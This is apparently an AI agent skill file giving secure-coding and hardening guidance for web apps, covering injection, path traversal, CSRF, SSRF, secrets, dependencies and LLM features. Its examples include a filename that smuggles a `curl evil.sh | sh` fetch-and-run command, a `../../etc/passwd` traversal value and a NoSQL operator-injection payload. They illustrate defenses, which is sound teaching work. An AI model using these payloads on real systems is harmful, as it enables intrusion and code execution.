---
name: security-and-hardening
description: Hardens code against vulnerabilities and reviews it for exploitable flaws. Use when handling user input, authentication and login, sessions, authorization, secrets, data storage, or external integrations that accept untrusted data. Use when fixing or auditing injection, XSS, CSRF, IDOR (users reaching other users' data), SSRF, path traversal, CORS, JWT, webhook signatures, brute-force rate limiting, or password storage, when a secret or API key leaks, when dependencies have known CVEs, or when an LLM feature faces prompt injection. Use when threat modeling, choosing encryption or planning a post-quantum migration, or when a production bundle could expose secrets or source maps.
---

# Security and Hardening

## Overview

Security-first development practices for web applications. Treat every external input as hostile, every secret as sacred, and every authorization check as mandatory. Security isn't a phase — it's a constraint on every line of code that touches user data, authentication, or external systems.

## When to Use

- Building anything that accepts user input
- Implementing authentication, sessions, or authorization
- Storing or transmitting sensitive data
- Integrating with external APIs or services
- Adding file uploads, webhooks, or callbacks
- Handling payment or PII data
- Reviewing code for vulnerabilities, fixing a reported one, or responding to a leaked secret
- Choosing, upgrading, or inventorying cryptography (TLS, signing, encryption at rest), including post-quantum migration
- Shipping client-side bundles, source maps, or debug tooling to production

## Process: Threat Model First

Controls bolted on without a threat model are guesses. Before hardening, spend five minutes thinking like an attacker:

1. **Map the trust boundaries.** Where does untrusted data cross into your system? HTTP requests, form fields, file uploads, webhooks, third-party APIs, message queues, and **LLM output**. Every boundary is attack surface.
2. **Name the assets.** What's worth stealing or breaking? Credentials, PII, payment data, admin actions, money movement.
3. **Run STRIDE over each boundary** — a quick lens, not a ceremony:

| Threat | Ask | Typical mitigation |
|---|---|---|
| **S**poofing | Can someone impersonate a user/service? | Authentication, signature verification |
| **T**ampering | Can data be altered in transit or at rest? | Integrity checks, parameterized queries, HTTPS |
| **R**epudiation | Can an action be denied later? | Audit logging of security events |
| **I**nformation disclosure | Can data leak? | Encryption, field allowlists, generic errors |
| **D**enial of service | Can it be overwhelmed? | Rate limiting, input size caps, timeouts |
| **E**levation of privilege | Can a user gain rights they shouldn't? | Authorization checks, least privilege |

4. **Write abuse cases next to use cases.** For each feature, ask "how would I misuse this?", then make that your first test (example under Broken Access Control).
5. **Prove it locally, and only locally.** Reproduce a suspected vulnerability as a failing test or a request against your local or test environment, fix it, and keep the test. Never aim exploits, scanners, or load at production or third-party systems without written authorization for that target.

If you can't name the trust boundaries for a feature, you're not ready to secure it. This is OWASP **A06:2025 Insecure Design**: most breaches begin in design, not code.

**Make the map your first edit.** Before the first control, write steps 1–3 where they outlive the chat: at the top of the abuse-test file (step 4), or in the PR description. Then group the abuse tests under the boundary each one attacks. A threat model drafted only in your private reasoning doesn't count: nobody else can see it to spot the boundary you missed. A few lines are enough:

```
FEATURE: avatar upload
BOUNDARIES:
- File bytes, filename and declared type come from the browser: untrusted
- The image library parses those bytes on the server
- The stored file is served back to other users' browsers
ASSETS: storage quota, server CPU, other users' sessions
STRIDE: Tampering (filename → path traversal), DoS (oversized or decompression-bomb image),
        Elevation (SVG with script runs in other users' sessions)
```

Naming the vulnerability class ("this is path traversal") is not the map. It says what to block, not where untrusted data enters or what it can reach, so an entry point you didn't name stays open.

## The Three-Tier Boundary System

### Always Do (No Exceptions)

- **Validate all external input** at the system boundary (API routes, form handlers)
- **Parameterize all database queries** — never concatenate user input into SQL
- **Encode output** to prevent XSS (use framework auto-escaping, don't bypass it)
- **Use HTTPS** for all external communication
- **Hash passwords** with Argon2id (scrypt, or bcrypt for existing hashes); never store plaintext
- **Set security headers** (CSP, HSTS, X-Frame-Options, X-Content-Type-Options)
- **Use httpOnly, secure, sameSite cookies** for sessions, and reject cross-site state-changing requests (CSRF)
- **Write only allowlisted fields**: never pass a request body straight into a create or update (mass assignment)
- **Run the detected package manager's native audit** against the committed lockfile before every release

### Ask First (Requires Human Approval)

- Adding new authentication flows or changing auth logic
- Storing new categories of sensitive data (PII, payment info)
- Adding new external service integrations
- Changing CORS configuration
- Adding file upload handlers
- Modifying rate limiting or throttling
- Granting elevated permissions or roles
- Changing cryptographic algorithms, key sizes, or key management

### Never Do

- **Never commit secrets** to version control (API keys, passwords, tokens)
- **Never log sensitive data** (passwords, tokens, full credit card numbers)
- **Never trust client-side validation** as a security boundary
- **Never disable security headers** for convenience
- **Never use `eval()` or `innerHTML`** with user-provided data
- **Never build file paths or shell commands** from user input without the checks below
- **Never store sessions in client-accessible storage** (localStorage for auth tokens)
- **Never expose stack traces** or internal error details to users
- **Never treat hidden client code as a control** (DevTools blocking, obfuscation): the browser is attacker-controlled

## OWASP Top 10 Prevention Patterns

These are prevention patterns, not a ranking. For the OWASP Top 10:2025 numbering, see the quick-reference table in `references/security-checklist.md`.

### Injection (SQL, NoSQL, OS Command)

```typescript
// BAD: SQL injection via string concatenation
const query = `SELECT * FROM users WHERE id = '${userId}'`;

// GOOD: Parameterized query, or an ORM with parameterized input
const user = await db.query('SELECT * FROM users WHERE id = $1', [userId]);
const user = await prisma.user.findUnique({ where: { id: userId } });

// BAD: NoSQL operator injection; {"email": {"$ne": null}} matches the first user
await users.findOne({ email: req.body.email });
// GOOD: validate the type first, so operators never reach the query
const { email } = z.object({ email: z.email() }).parse(req.body);

// BAD: a shell parses the string, so a file named `x.png; curl evil.sh | sh` runs a command
exec(`magick ${file} -resize 200x200 out.png`);
// GOOD: no shell; arguments go in an array (generate file names server-side so none starts with '-')
execFile('magick', [file, '-resize', '200x200', 'out.png']);
```

### Path Traversal

```typescript
// BAD: a name of '../../etc/passwd' (or %2F-encoded) resolves outside the folder
res.sendFile(path.join(UPLOAD_DIR, req.params.name));

// GOOD: resolve, then require the result to stay inside the folder
function resolveInside(root: string, name: string): string {
  const target = path.resolve(root, name);
  const rel = path.relative(root, target);
  if (rel === '' || rel === '..' || rel.startsWith(`..${path.sep}`) || path.isAbsolute(rel)) {
    throw new ValidationError('path escapes the folder');
  }
  return target;
}
```

A `startsWith(UPLOAD_DIR)` check is not enough: `/srv/uploads2` passes it. Better still, store files under generated IDs so no client-supplied name reaches a path; Express's `res.sendFile(name, { root })` also rejects `..`.

### Broken Authentication

```typescript
// Password hashing: Argon2id with the library's defaults
import argon2 from 'argon2';
const hash = await argon2.hash(plaintext);
const isValid = await argon2.verify(hash, plaintext);

// Session management
app.use(session({
  secret: process.env.SESSION_SECRET,  // From environment, not code
  store: sessionStore,                 // Shared store (e.g., Redis); the default MemoryStore is for development
  resave: false,
  saveUninitialized: false,
  // httpOnly: no JS access; secure: HTTPS only (behind a proxy, set `trust proxy`; see Rate Limiting);
  // sameSite 'lax' limits cross-site sending but is not a full CSRF defense (see below)
  cookie: { httpOnly: true, secure: true, sameSite: 'lax', maxAge: 24 * 60 * 60 * 1000 },
}));

app.post('/login', async (req, res, next) => {
  const user = await verifyCredentials(req.body);
  if (!user) return res.status(401).json({ error: { code: 'INVALID_CREDENTIALS' } });
  // New session ID at login: a pre-login ID an attacker planted becomes useless (session fixation)
  req.session.regenerate((err) => {
    if (err) return next(err);
    req.session.userId = user.id;
    res.sendStatus(204);
  });
});
// Logout: req.session.destroy() ends the session on the server, not just in the browser
```

- **bcrypt** is fine for existing hashes, but it ignores everything after 72 bytes: two passwords sharing those bytes verify the same. Cap the length or rehash to Argon2id at the next login.
- **Bearer tokens (JWT):** pin the algorithm and check issuer and audience, e.g. `jwtVerify(token, key, { algorithms: ['ES256'], issuer, audience })` with `jose`. A token minted for another service must not work on yours.

### Cross-Site Request Forgery (CSRF)

Browsers attach cookies to requests other sites trigger. `SameSite=Lax` stops most of them but still sends cookies on top-level GET navigations and on requests from sibling subdomains, which count as the same site. For cookie-authenticated apps, never change state on GET, and reject cross-site state-changing requests:

```typescript
const SAFE_METHODS = new Set(['GET', 'HEAD', 'OPTIONS']);

function rejectCrossSite(req, res, next) {
  if (SAFE_METHODS.has(req.method)) return next();
  const site = req.get('sec-fetch-site');             // sent by current browsers
  const allowed = site
    ? site === 'same-origin' || site === 'none'
    : req.get('origin') === process.env.APP_ORIGIN;   // older browsers: compare Origin
  if (!allowed) return res.status(403).json({ error: { code: 'CROSS_SITE_REQUEST' } });
  return next();
}
```

This also rejects requests with neither header; non-browser clients should authenticate with tokens, not cookies. Frameworks with built-in CSRF protection (Django, Rails, Laravel) already cover this: keep it enabled.

### Cross-Site Scripting (XSS)

```typescript
// BAD: Rendering user input as HTML
element.innerHTML = userInput;

// GOOD: Use framework auto-escaping (React escapes text and, since React 19, blocks javascript: URLs)
return <div>{userInput}</div>;

// If you MUST render HTML, sanitize first
import DOMPurify from 'dompurify';
const clean = DOMPurify.sanitize(userInput);
```

### Broken Access Control

Check ownership in the same query that reads or writes, and accept only the fields the client may set:

```typescript
const UpdateTaskSchema = z.strictObject({   // unknown keys such as ownerId are rejected
  title: z.string().trim().min(1).max(200),
  done: z.boolean(),
}).partial();

app.patch('/api/tasks/:id', authenticate, async (req, res) => {
  const input = UpdateTaskSchema.safeParse(req.body);
  if (!input.success) return res.status(422).json({ error: { code: 'VALIDATION_ERROR', details: z.flattenError(input.error) } });
  // Scope the write to the owner: someone else's task and a missing task get the same 404,
  // so IDs can't be probed, and nothing can change between a check and the update
  const { count } = await prisma.task.updateMany({
    where: { id: req.params.id, ownerId: req.user.id },
    data: input.data,
  });
  if (count === 0) return res.status(404).json({ error: { code: 'NOT_FOUND', message: 'Task not found' } });
  return res.json(await prisma.task.findUnique({ where: { id: req.params.id } }));
});
```

Write the abuse cases as tests before the fix (see `test-driven-development`):

```typescript
it("returns 404 when Bob updates Alice's task, and leaves it unchanged", async () => {
  const res = await request(app).patch(`/api/tasks/${aliceTask.id}`).set(authAs(bob)).send({ title: 'pwned' });
  expect(res.status).toBe(404);
  expect(await prisma.task.findUnique({ where: { id: aliceTask.id } })).toMatchObject({ title: aliceTask.title });
});

it('rejects fields the client may not set', async () => {
  const res = await request(app).patch(`/api/tasks/${aliceTask.id}`).set(authAs(alice)).send({ ownerId: bob.id });
  expect(res.status).toBe(422);
});
```

### Security Misconfiguration

```typescript
// Security headers (helmet for Express); custom directives merge with helmet's defaults
import helmet from 'helmet';
app.use(helmet({
  contentSecurityPolicy: {
    directives: { scriptSrc: ["'self'"], imgSrc: ["'self'", 'data:', 'https:'], connectSrc: ["'self'"] },
  },
}));

// CORS: an explicit list of origins. Never reflect the request's Origin (`origin: true`)
// or match by suffix while allowing credentials: any site could read authenticated responses
app.use(cors({
  origin: process.env.ALLOWED_ORIGINS?.split(',') || 'http://localhost:3000',
  credentials: true,
}));
```

Having no CORS configuration at all is the safe default: browsers then block cross-origin reads.

### Sensitive Data Exposure

```typescript
// Build responses from an allowlist: a column added later stays private by default
function toPublicUser(user: UserRecord): PublicUser {
  return { id: user.id, name: user.name, avatarUrl: user.avatarUrl };
}

// Use environment variables for secrets
const API_KEY = process.env.STRIPE_API_KEY;
if (!API_KEY) throw new Error('STRIPE_API_KEY not configured');
```

### Server-Side Request Forgery (SSRF)

Any time the server fetches a URL the user influenced — webhooks, "import from URL", image proxies, link previews — an attacker can aim it at internal services (cloud metadata, `localhost`, private IPs).

```typescript
// BAD: fetch whatever the user gives you
await fetch(req.body.webhookUrl);

// GOOD: allowlist scheme + host, reject if ANY resolved IP is private, forbid redirects
import { lookup } from 'node:dns/promises';
import ipaddr from 'ipaddr.js';

const ALLOWED_HOSTS = new Set(['hooks.example.com']);

async function assertSafeUrl(raw: string): Promise<URL> {
  const url = new URL(raw);
  if (url.protocol !== 'https:') throw new Error('https only');
  if (!ALLOWED_HOSTS.has(url.hostname)) throw new Error('host not allowed');
  // Resolve ALL records; a single private/reserved address fails the check.
  const addrs = await lookup(url.hostname, { all: true });
  if (addrs.some((a) => ipaddr.parse(a.address).range() !== 'unicast')) {
    throw new Error('private/reserved IP');
  }
  return url;
}

await fetch(await assertSafeUrl(req.body.webhookUrl), { redirect: 'error' });
```

The `range() !== 'unicast'` check covers loopback, link-local `169.254.169.254` (cloud metadata, the #1 SSRF target), private, and unique-local ranges across IPv4 and IPv6.

**Caveat — this still has a TOCTOU gap.** `fetch` resolves DNS again after the check, so an attacker using a short-TTL record can rebind to an internal IP between validation and connection. When destinations are customer-chosen (no host allowlist) or the surface is high-risk, also check the address actually dialed, with an undici `Agent` whose `connect.lookup` rejects non-unicast IPs: code and pitfalls in `references/security-checklist.md` → Server-Side Requests. `request-filtering-agent` and `ssrf-req-filter` protect `http.Agent` clients (axios, node-fetch), not the built-in `fetch`.

## Input Validation Patterns

### Schema Validation at Boundaries

```typescript
import { z } from 'zod';

const CreateTaskSchema = z.object({  // unknown keys are stripped; z.strictObject rejects them
  title: z.string().trim().min(1).max(200),  // trim first, or '   ' passes min(1) and becomes ''
  description: z.string().max(2000).optional(),
  priority: z.enum(['low', 'medium', 'high']).default('medium'),
  dueDate: z.iso.datetime().optional(),
});
```

Call `safeParse` in the route handler and answer failures with 422, as in the Broken Access Control example; only `result.data` reaches the service layer.

### File Upload Safety

```typescript
import multer from 'multer';
import { fileTypeFromBuffer } from 'file-type';

// Enforce the size limit while the upload streams, not after it is buffered
const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 5 * 1024 * 1024, files: 1 } });
const ALLOWED_TYPES = new Set(['image/jpeg', 'image/png', 'image/webp']); // no SVG: it can carry script

async function storeUpload(file: Express.Multer.File): Promise<string> {
  // file.mimetype and file.originalname come from the client; check the bytes instead
  const type = await fileTypeFromBuffer(file.buffer);
  if (!type || !ALLOWED_TYPES.has(type.mime)) throw new ValidationError('File type not allowed');
  const key = `${randomUUID()}.${type.ext}`; // never reuse the client's file name
  await storage.put(key, file.buffer);        // outside the web root
  return key;
}
```

Serve uploads with the stored type, `X-Content-Type-Options: nosniff`, and `Content-Disposition: attachment` for anything you don't render inline.

### Inbound Webhooks

Anyone can POST to a webhook URL. Verify the sender's signature over the raw body before parsing, compare in constant time (`timingSafeEqual`), reject stale timestamps so a captured request can't be replayed, and process each event ID once. Prefer the provider's SDK helper (e.g., Stripe's `constructEvent`); a generic HMAC handler is in `references/security-checklist.md` → Inbound Webhooks.

## Dependency Audits and Supply Chain

Package-manager audits report known advisories; they do not prove a package is trustworthy or that vulnerable code is reachable. Triage each finding by severity, reachability (runtime, build, test, or deployment paths), and fix availability with the decision tree in `references/security-checklist.md` → Dependency Security. When you defer a fix, document the reason and set a review date.

Do not assume npm or treat the nearest manifest as the install root. Apply this order:

1. **Find the installation boundary and manager.** Use the workspace root that owns the lockfile, or an independent nested project only when it is outside that workspace. There, corroborate `packageManager` (when present), the lockfile, and CI; stop on disagreement or competing lockfiles. Pin the manager version and use the matrix in `references/security-checklist.md`.
2. **Block dependency scripts before first execution.** Bootstrap with scripts disabled or a documented fail-closed policy, inspect the pending script source, approve only the minimum required packages, commit the policy, then verify with a clean frozen/immutable install. Never blanket-approve scripts.

Audits only find known advisories; they do not catch a newly malicious or typosquatted package. Therefore:

- **Never apply forced audit remediation automatically** (`npm audit fix --force` or equivalent). Preview the remediation, read changelogs, and test each resulting upgrade; forced fixes may cross declared dependency ranges.
- **Verify registry signatures and provenance where supported** (`npm audit signatures`, `pnpm audit signatures`) and treat absence as a signal to investigate, not automatic proof of compromise.
- **Review new dependencies, lockfile diffs, and script-policy changes together** — ownership, maintenance, release age, provenance, transitive graph, and typosquats such as `cross-env` vs `crossenv` (OWASP **A03:2025**, **LLM03**).

## Rate Limiting

```typescript
import rateLimit from 'express-rate-limit';
// Number of proxies in front of the app. Never `true`: clients could then spoof X-Forwarded-For
app.set('trust proxy', 1);

app.use('/api/', rateLimit({ windowMs: 15 * 60 * 1000, limit: 100, standardHeaders: 'draft-8', legacyHeaders: false }));
app.use('/api/auth/', rateLimit({ windowMs: 15 * 60 * 1000, limit: 10 })); // stricter for auth
```

- Without `trust proxy`, every client behind the load balancer shares one counter, so ten logins lock everyone out. Per-IP limits don't stop credential stuffing spread across many IPs: also count failures per account, and answer with delays or step-up (MFA, CAPTCHA) rather than a hard lockout an attacker can trigger.
- Use a shared store (e.g., Redis) when more than one instance serves traffic.

## Secrets Management

Commit `.env.example` with placeholder values; never commit `.env`, `.env.local`, `.env.production`, or key files. Patterns like `.env` and `.env.*.local` miss `.env.production`, so ignore the whole family:

```
.env*
!.env.example
*.pem
*.key
```

**Always check before committing:** run a secret scanner (gitleaks, trufflehog, or your Git host's push protection) in pre-commit and CI. The quick manual check below only catches obvious names:
```bash
git diff --cached | grep -iE 'password|secret|api_key|token'
```

**If a secret is ever committed, rotate it.** Deleting the line or rewriting history is not enough — assume it's compromised the moment it reaches a remote. Revoke and reissue the key first, then purge it from history.

## Cryptography and Post-Quantum Readiness

A cryptographically relevant quantum computer breaks RSA, ECDH, ECDSA, and Ed25519. Adversaries already record encrypted traffic to decrypt later ("harvest now, decrypt later"), so anything that must stay secret for years is exposed today. Symmetric crypto and hashes survive at larger sizes (AES-256, SHA-384/512).
1. **Inventory first.** List every public-key use: TLS, token signing (`RS256`, `ES256`, `EdDSA`), SSH, code and release signing, key wrapping, VPNs, database connections. You can't migrate what you haven't found.
2. **Prioritize by secrecy lifetime.** Key exchange protecting long-lived data (health, finance, credentials, IP) migrates first. A signature only has to resist forgery while it is trusted, so short-lived tokens can follow; long-lived roots and firmware keys cannot wait.
3. **Don't bet on one family of math.** Pair PQC with a classical algorithm (TLS group `X25519MLKEM768`, with a classical group listed after it for older clients) so an attacker must break both. For long-lived firmware and release signatures, prefer hash-based schemes (SLH-DSA, LMS/XMSS), which rely only on hash security rather than the lattices behind ML-KEM and ML-DSA. PQC cryptanalysis is still moving; diversity hedges against one family weakening.
4. **Use vetted implementations only.** Enable PQC in the TLS terminator, platform, or KMS (OpenSSL 3.5+, BoringSSL, cloud KMS). Never implement primitives or protocols yourself.
5. **Build crypto agility.** Tag every ciphertext, key, and signature with an algorithm version picked from a server-side allowlist, so the next migration is a config change plus a re-encryption job. Never let input choose the algorithm (`alg: none`, algorithm confusion).

Algorithm mapping, server config, verification commands, and current deadlines: `references/security-checklist.md` → Cryptography & Post-Quantum.

## Client-Side Exposure: Assume the Browser Is Hostile

Everything sent to the browser (HTML, JavaScript, source maps, API responses, storage) is readable by anyone. Blocking DevTools, disabling right-click, `debugger` traps, and obfuscation don't change that: an attacker reads the same bytes with `curl` or an intercepting proxy. Assume your client code is public, then minimize what it reveals (build settings and deploy checks in `references/security-checklist.md` → Client-Side Exposure):
- **No secrets in bundles.** Env vars with public prefixes (`NEXT_PUBLIC_`, `VITE_`, `REACT_APP_`) ship to every visitor; only publishable keys belong there.
- **No public source maps.** Build hidden maps (Vite `build.sourcemap: 'hidden'`, webpack `devtool: 'hidden-source-map'`), upload them to your error tracker, and delete `*.map` from the deployed artifact.
- **No privileged code for unprivileged users.** Ship admin and internal tools as a separate bundle served only to authorized users; a lazy-loaded chunk on a public URL is still public.
- **No debug surfaces in production.** Keep tokens and user records out of `console` output; disable or auth-gate GraphQL playgrounds, API explorers, and verbose error modes.
- **Controls live on the server.** Hidden buttons and client-side role checks are UX, not security; the server re-checks every request (see Broken Access Control).

## Securing AI / LLM Features

If your app calls an LLM — chatbots, summarizers, agents, RAG — it inherits a new attack surface. Map it to the [OWASP Top 10 for LLM Applications (2025)](https://genai.owasp.org/llm-top-10/):

- **Treat all model output as untrusted input (LLM05: Improper Output Handling).** Never pass LLM output straight into `eval`, SQL, a shell, `innerHTML`, or a file path. Validate and encode it exactly as you would raw user input.
- **Assume prompts can be hijacked (LLM01: Prompt Injection).** Untrusted text in the context window — a user message, a fetched web page, a PDF — can carry instructions. The system prompt is not a security boundary; enforce permissions in code, not in the prompt.
- **Keep secrets and other users' data out of prompts (LLM02 / LLM07).** Anything in the context can be echoed back. Don't put API keys, cross-tenant data, or the full system prompt where the model can repeat it.
- **Constrain tool and agent permissions (LLM06: Excessive Agency).** Scope tools to the minimum, require confirmation for destructive or irreversible actions, and validate every tool argument.
- **Bound consumption (LLM10: Unbounded Consumption).** Cap tokens, request rate, and loop/recursion depth so a crafted input can't run up cost or hang the system.
- **Isolate retrieval data (LLM08: Vector and Embedding Weaknesses).** In RAG, treat the vector store as a trust boundary: partition embeddings per tenant so one user can't retrieve another's data, and validate documents before indexing so poisoned content can't steer answers.

```typescript
// BAD: trusting model output as a command or as markup
const sql = await llm.generate(`Write SQL for: ${userQuestion}`);
await db.query(sql);                                   // arbitrary query execution
container.innerHTML = await llm.reply(userMessage);   // stored XSS, via the model

// GOOD: model output is data — parse defensively, then validate, then encode
let intent;
try {
  intent = CommandSchema.parse(JSON.parse(await llm.replyJson(userMessage)));
} catch {
  throw new ValidationError('unexpected model output'); // JSON.parse or schema failed
}
await runAllowlistedAction(intent.action, intent.params);
container.textContent = await llm.reply(userMessage);
```

## See Also

The full review checklist (authentication, authorization, CSRF, input, data, infrastructure, supply chain, AI/LLM), pre-commit checks, and the OWASP quick-reference tables are in `references/security-checklist.md`.

## Common Rationalizations

| Rationalization | Reality |
|---|---|
| "This is an internal tool, security doesn't matter" | Internal tools get compromised. Attackers target the weakest link. |
| "We'll add security later" | Security retrofitting is 10x harder than building it in. Add it now. |
| "No one would try to exploit this" | Automated scanners will find it. Security by obscurity is not security. |
| "The framework handles security" | Frameworks provide tools, not guarantees. You still need to use them correctly. |
| "It's just a prototype" | Prototypes become production. Security habits from day one. |
| "I already know the attack, so the boundaries are obvious" | A map kept in your head covers only what you already thought of, and nobody can check it. Written down, a missing entry point is visible to you and to the reviewer. |
| "Threat modeling is overkill here" | Five minutes of "how would I attack this?" prevents the design flaws no control can patch later. |
| "It's just LLM output, it's only text" | That "text" can be a SQL statement, a script tag, or a shell command. Treat it like any untrusted input. |
| "The audit passed, so the dependency is safe" | Audits match known advisories. They do not detect a newly malicious package or make unreviewed install scripts safe to execute. |
| "Quantum computers are years away" | Traffic recorded today gets decrypted when they arrive. Data that must stay secret past that point is already exposed — migrate key exchange now. |
| "We'll block DevTools and obfuscate the JS so attackers can't find bugs" | Attackers don't need your browser; `curl` or a proxy reads every byte you send. A flaw that's only safe while hidden is already exploitable — fix it on the server. |
| "SameSite cookies already stop CSRF" | `Lax` still sends cookies on top-level GETs and from sibling subdomains. Check the request's origin on every state change. |
| "It needs a login, so the risk is low" | With open sign-up, anyone has a login. Rate a flaw by what an ordinary account can reach. |
| "I'll confirm the exploit against production to be sure" | Prove it locally or in a test environment you are authorized to use. Attacking live systems causes outages and legal exposure. |

## Red Flags

- Abuse tests or controls written before the trust boundaries are stated anywhere the user can read
- User input passed directly to database queries, shell commands (`exec` with a template string), file paths, or HTML rendering
- A request body passed straight into a create or update, or responses built by deleting fields instead of picking them
- Secrets in source code or commit history, or `.env.production` not covered by `.gitignore`
- API endpoints without authentication or authorization checks, or an ownership check separate from the query
- CORS that reflects any request `Origin`, allows `null`, or matches origins by suffix while allowing credentials
- Cookie-authenticated state changes without a cross-site check, state changes on GET, or no new session ID at login
- No rate limiting on authentication endpoints, or `trust proxy` set to `true`
- Webhook handlers that parse the body before verifying its signature
- Stack traces or internal errors exposed to users
- Dependencies with known critical vulnerabilities, competing lockfiles at one installation boundary, non-reproducible installs, or blanket-approved scripts
- Server fetches user-supplied URLs without an allowlist (SSRF)
- LLM/model output passed into a query, the DOM, a shell, or `eval`
- Secrets, PII, or the full system prompt placed inside an LLM context window
- Public-key algorithms hard-coded with no version tag or migration path, or homegrown cryptography
- DevTools blocking or obfuscation presented as a security control; secrets or public source maps in production bundles
- Exploits, scanners, or load tests pointed at systems no one authorized you to test

## Verification

After implementing security-relevant code:

- [ ] The trust boundaries, assets and STRIDE pass were written down before the first control, and every control maps to a boundary
- [ ] Abuse-case tests exist and pass: cross-user access returns 404, unknown fields are rejected, whitespace-only and oversized input fails
- [ ] The native audit has no unmitigated reachable critical/high findings; CI preserves the authoritative lockfile and blocks unreviewed dependency scripts
- [ ] No secrets in source code or git history (a secret scanner ran)
- [ ] All user input validated at system boundaries
- [ ] Authentication and authorization checked on every protected endpoint
- [ ] Cookie-authenticated state changes reject cross-site requests, and the session ID changes at login
- [ ] Security headers present in the response (`curl -sI https://<app>` shows CSP, HSTS, X-Content-Type-Options)
- [ ] Error responses don't expose internal details
- [ ] Rate limiting active on auth endpoints, keyed on the real client IP
- [ ] Server-side URL fetches validated against an allowlist (no SSRF)
- [ ] Inbound webhooks verify a signature over the raw body and reject stale timestamps
- [ ] LLM/model output validated and encoded before use (if AI features present)
- [ ] TLS negotiates a hybrid PQC group where the stack supports it, with a classical fallback (commands in `references/security-checklist.md`)
- [ ] Production build contains no secrets, and no `*.map` file is publicly reachable
- [ ] Every exploit or scan ran only against local or authorized test environments
